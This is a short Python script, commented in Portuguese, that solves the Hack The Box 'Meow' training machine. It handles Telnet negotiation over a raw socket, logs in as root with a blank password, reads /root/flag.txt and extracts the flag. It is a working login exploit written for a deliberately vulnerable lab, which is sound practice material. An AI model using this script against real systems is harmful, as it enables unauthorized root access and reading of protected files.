#!/usr/bin/env python3
"""HTB Meow — login Telnet como root (senha em branco) por socket cru, lê a flag.
Uso: python meow.py <target-ip>
(Windows nao traz cliente telnet; isto trata a negociacao IAC na mao.)"""
import socket, sys, time, re

if len(sys.argv) < 2:
    print("uso: python meow.py <target-ip>"); sys.exit(1)
host, port = sys.argv[1], 23

s = socket.create_connection((host, port), timeout=15)
s.settimeout(4)
buf = b""

def drain():
    global buf
    try:
        while True:
            c = s.recv(4096)
            if not c: break
            buf += c
    except socket.timeout:
        pass

def iac_reply(data):
    # recusa toda opcao (DO->WONT, WILL->DONT) ate chegar no prompt de login
    out = b""; i = 0
    while i < len(data):
        if data[i] == 255 and i + 2 < len(data):
            cmd, opt = data[i+1], data[i+2]
            if cmd == 253:   out += bytes([255, 252, opt])
            elif cmd == 251: out += bytes([255, 254, opt])
            i += 3
        else:
            i += 1
    return out

for _ in range(6):
    time.sleep(1); before = len(buf); drain()
    r = iac_reply(buf[before:])
    if r: s.sendall(r)
    if b"login" in buf.lower(): break

s.sendall(b"root\r\n"); time.sleep(2); drain()
s.sendall(b"\r\n");     time.sleep(2); drain()          # senha em branco

s.sendall(b"cat /root/flag.txt\r\n")
flag = None
for _ in range(10):
    time.sleep(1); drain()
    m = re.search(rb'\b[0-9a-f]{32}\b', buf)
    if m: flag = m.group().decode(); break

print(">>> FLAG MEOW:", flag if flag else "(nao capturada)")
s.close()
